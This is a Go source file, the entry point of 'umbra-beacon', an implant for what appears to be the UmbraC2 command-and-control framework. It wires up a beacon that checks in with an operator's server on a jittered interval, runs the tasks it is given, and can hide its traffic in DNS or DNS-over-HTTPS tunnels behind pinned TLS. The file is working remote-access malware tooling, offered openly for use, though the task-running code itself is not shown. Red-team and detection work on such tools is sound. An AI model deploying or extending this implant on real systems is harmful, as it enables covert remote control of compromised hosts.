// Command umbra-beacon is the Go implant of UmbraC2.
//
// The beacon is small on purpose: it speaks the protocol of the server,
// it runs the tasks it is given, and it says plainly what it cannot do.
// There is no module loader, no persistence and no desktop access in
// this build; the Rust and the Kotlin implants carry those.
//
// The pre-shared key comes from the environment or from the command
// line, and it is the hex key that "umbra-server -gen-psk" prints.
package main

import (
	"context"
	"encoding/hex"
	"errors"
	"flag"
	"fmt"
	"os"
	"os/signal"
	"strings"
	"syscall"
	"time"

	"github.com/thesyntax1/UmbraC2/implant/go/internal/beacon"
)

// minKeyLen is the shortest key the server accepts.
const minKeyLen = 16

func main() {
	if err := run(); err != nil {
		fmt.Fprintf(os.Stderr, "umbra-beacon: %v\n", err)
		os.Exit(1)
	}
}

// run is the body of the command, so the flags can be parsed in one
// place and every failure ends in the same message.
func run() error {
	var (
		server    = flag.String("server", os.Getenv("UMBRA_SERVER"), "the address of the server, host:port")
		pskText   = flag.String("psk", os.Getenv("UMBRA_PSK"), "the pre-shared key of the agent, in hex")
		pskFile   = flag.String("psk-file", os.Getenv("UMBRA_PSK_FILE"), "the file that holds the pre-shared key, in hex")
		id        = flag.String("id", os.Getenv("UMBRA_AGENT_ID"), "the name this implant registers under")
		sleep     = flag.Duration("sleep", 30*time.Second, "the interval between two check-ins")
		jitter    = flag.Int("jitter", 20, "the width of the jitter window, in percent")
		verbose   = flag.Bool("verbose", false, "write a line per event to the standard error")
		tlsMode   = flag.String("tls", "off", "wrap the connection: off, ca or pin")
		tlsCA     = flag.String("tls-ca", "", "the PEM bundle of the authorities to trust (mode ca)")
		tlsPin    = flag.String("tls-pin", "", "the hex SHA-256 of the server's public key (mode pin)")
		tlsName   = flag.String("tls-name", "", "the name the certificate is checked against (default: the host)")
		tlsCert   = flag.String("tls-cert", "", "the PEM certificate this implant presents (mutual TLS)")
		tlsKey    = flag.String("tls-key", "", "the PEM key of that certificate")
		tlsSkip   = flag.Bool("tls-insecure", false, "skip the chain check (a lab with a self-signed certificate)")
		transport = flag.String("transport", os.Getenv("UMBRA_TRANSPORT"), "the transport: tcp, dns or doh")
		dohURL    = flag.String("doh-url", os.Getenv("UMBRA_DOH_URL"), "the DoH resolver endpoint (transport doh)")
		dnsDomain = flag.String("dns-domain", os.Getenv("UMBRA_DNS_DOMAIN"), "the tunnel domain (transport dns/doh)")
		dnsResolv = flag.String("dns-resolver", os.Getenv("UMBRA_DNS_RESOLVER"), "the resolver to ask (transport dns)")
		selfTest  = flag.Bool("selftest", false, "run the offline protocol tests and exit")
		showVer   = flag.Bool("version", false, "print the version and exit")
	)
	flag.Parse()

	if *showVer {
		fmt.Printf("umbra-beacon %s (go)\n", beacon.Version)
		return nil
	}
	if *selfTest {
		if err := beacon.SelfTest(); err != nil {
			return err
		}
		fmt.Println("selftest: ok (upk, aead, session, replay protection, handshake, cycle)")
		return nil
	}

	psk, err := loadKey(*pskText, *pskFile)
	if err != nil {
		return err
	}
	log := func(string, ...any) {}
	if *verbose {
		log = func(format string, args ...any) {
			fmt.Fprintf(os.Stderr, "umbra-beacon: "+format+"\n", args...)
		}
	}
	// The TLS options are validated before the first connection, so a
	// mistyped pin fails at the start rather than on the third check-in of
	// a host nobody can reach.
	tlsOpts := beacon.TLSOptions{
		Mode:               *tlsMode,
		CAFile:             *tlsCA,
		Pin:                *tlsPin,
		ServerName:         *tlsName,
		CertFile:           *tlsCert,
		KeyFile:            *tlsKey,
		InsecureSkipVerify: *tlsSkip,
	}
	if err := tlsOpts.Validate(); err != nil {
		return err
	}
	impl, err := beacon.New(beacon.Config{
		Server:      *server,
		PSK:         psk,
		ID:          *id,
		Sleep:       *sleep,
		JitterPct:   *jitter,
		TLS:         tlsOpts,
		Transport:   *transport,
		DoHURL:      *dohURL,
		DNSDomain:   *dnsDomain,
		DNSResolver: *dnsResolv,
		Log:         log,
	})
	if err != nil {
		return err
	}
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	return impl.Run(ctx)
}

// loadKey reads the pre-shared key: from the command line, from a file
// or from the environment.
//
// The key is hex in every shape, and it has to be at least sixteen bytes
// long, which is the rule of the server as well.
//
// The command line and the file may both be set, but they may not
// disagree.  The file wins silently in the obvious reading, and that is
// the reading that hurts: an operator changes UMBRA_PSK in a unit file
// while the old key is still in -psk, the beacon dials with the old one,
// the handshake is refused and the host never checks in -- with no line
// anywhere that says a key was ignored.  Two shapes that agree are one
// key and are accepted; two that differ are an operator mistake and are
// named.
func loadKey(text, path string) ([]byte, error) {
	if text == "" && path == "" {
		return nil, errors.New("the beacon needs a pre-shared key: set UMBRA_PSK or pass -psk")
	}
	raw := strings.TrimSpace(text)
	if path != "" {
		content, err := os.ReadFile(path)
		if err != nil {
			return nil, fmt.Errorf("read the key file: %w", err)
		}
		fromFile := strings.TrimSpace(string(content))
		if raw != "" && !strings.EqualFold(raw, fromFile) {
			return nil, errors.New("the key on the command line and the key in the file are different: pass -psk or -psk-file, not both")
		}
		raw = fromFile
	}
	key, err := hex.DecodeString(strings.TrimSpace(raw))
	if err != nil {
		return nil, fmt.Errorf("the pre-shared key is not hex: %w", err)
	}
	if len(key) < minKeyLen {
		return nil, fmt.Errorf("the pre-shared key decodes to %d bytes, it has to be at least %d", len(key), minKeyLen)
	}
	return key, nil
}
